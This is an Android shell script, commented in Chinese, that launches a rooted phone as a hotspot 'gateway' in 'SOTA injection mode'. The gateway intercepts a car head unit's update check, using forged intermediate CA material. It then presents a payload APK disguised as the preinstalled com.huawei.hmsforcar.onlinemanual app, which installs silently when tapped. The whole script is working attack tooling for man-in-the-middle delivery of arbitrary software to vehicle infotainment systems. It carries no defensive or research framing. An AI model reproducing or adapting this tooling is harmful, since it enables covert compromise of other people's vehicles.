#!/system/bin/sh
# 启动网关（SOTA 注入模式）。在网关手机上以 root 执行：sh /data/local/tmp/gw_sota.sh
# 目录约定：/data/local/tmp/gateway（二进制）、/data/local/tmp/www（下发目录，SOTA 载荷 APK 放这里）、
#           /data/local/tmp/ca.json（中间 CA 材料，见 cas_data.go）
# 车机连上本机热点后，车机管家 → 检查更新 → 目标应用出现"更新"→ 点击即静默安装 www 目录里的 APK。
G=/data/local/tmp
cd $G || exit 1
# 载荷文件名（www 目录内）与伪装目标：目标必须是车机已安装、且会出现在上报清单里的应用；"功能介绍"是无用的预装应用
APK=${APK:-WhitelistHelper.apk}
TARGET=${TARGET:-com.huawei.hmsforcar.onlinemanual}
[ -f sota_shape.txt ] || echo object > sota_shape.txt     # data 必须是对象（数组放在 data.app_versions）
setsid nohup ./gateway -setup -www $G/www \
  -ca-file $G/ca.json -ca "${CA:-myca}" \
  -dump '*' -log $G/gateway.log \
  -inject-sota -sota-apk "$APK" -sota-target "$TARGET" -sota-shape-file $G/sota_shape.txt \
  >/dev/null 2>&1 &
sleep 3
pgrep -x gateway >/dev/null && echo "gateway started (sota payload=$APK target=$TARGET)" || { echo "gateway failed:"; tail -n 5 $G/gateway.log; }
